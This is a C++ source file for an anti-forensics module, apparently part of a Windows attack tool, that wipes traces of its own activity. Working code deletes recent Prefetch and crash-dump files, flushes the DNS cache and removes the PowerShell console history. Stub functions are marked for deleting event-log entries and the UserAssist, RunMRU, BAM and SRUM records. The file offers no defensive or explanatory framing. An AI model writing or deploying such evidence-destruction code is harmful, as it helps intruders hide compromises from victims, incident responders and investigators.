#include "anti/anti_forensics.h"
#include "util/log.h"
#include <windows.h>
#include <filesystem>
#include <chrono>
#include <cstdlib>

namespace fs = std::filesystem;

namespace anti {

void wipe_all() {
    klog::info("[anti] wipe_all starting");
    wipe_event_log_tail(300);
    wipe_prefetch_recent(300);
    wipe_bam_self();
    wipe_userassist_recent();
    wipe_runmru_recent();
    wipe_crash_dumps_recent();
    zero_our_strings();
    trim_srum_self();

    // auth artifacts
    wipe_dns_cache();
    wipe_console_history();
    klog::info("[anti] wipe_all done");
}

void wipe_event_log_tail(int seconds) {
    (void)seconds;
    // TODO: delete recent Security/System/Application events for our PID
}

void wipe_prefetch_recent(int seconds) {
    std::error_code ec;
    fs::path dir = "C:\\Windows\\Prefetch";
    if (!fs::exists(dir, ec)) return;
    auto now = fs::file_time_type::clock::now();
    for (auto& e : fs::directory_iterator(dir, ec)) {
        if (ec) break;
        if (!e.is_regular_file()) continue;
        auto mtime = fs::last_write_time(e.path(), ec);
        if (ec) continue;
        auto age = std::chrono::duration_cast<std::chrono::seconds>(now - mtime).count();
        if (age <= seconds) fs::remove(e.path(), ec);
    }
}

void wipe_bam_self()          { /* TODO */ }
void wipe_userassist_recent() { /* TODO */ }
void wipe_runmru_recent()     { /* TODO */ }

void wipe_crash_dumps_recent() {
    std::error_code ec;
    const char* env = std::getenv("LOCALAPPDATA");
    if (!env) return;
    fs::path dir = fs::path(env) / "CrashDumps";
    if (!fs::exists(dir, ec)) return;
    auto now = fs::file_time_type::clock::now();
    for (auto& e : fs::directory_iterator(dir, ec)) {
        if (ec) break;
        if (!e.is_regular_file()) continue;
        auto mtime = fs::last_write_time(e.path(), ec);
        if (ec) continue;
        auto age = std::chrono::duration_cast<std::chrono::seconds>(now - mtime).count();
        if (age <= 300) fs::remove(e.path(), ec);
    }
}

void zero_our_strings() { /* TODO */ }
void trim_srum_self()   { /* TODO */ }

void wipe_dns_cache() {
    system("ipconfig /flushdns >nul 2>&1");
}

void wipe_console_history() {
    system("doskey /reinstall >nul 2>&1");
    const char* local = std::getenv("APPDATA");
    if (local) {
        std::string ps_history = std::string(local) +
            "\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt";
        std::error_code ec;
        fs::remove(ps_history, ec);
    }
}

void wipe_session_token(uint8_t* token, size_t len) {
    if (token && len) SecureZeroMemory(token, len);
}

}
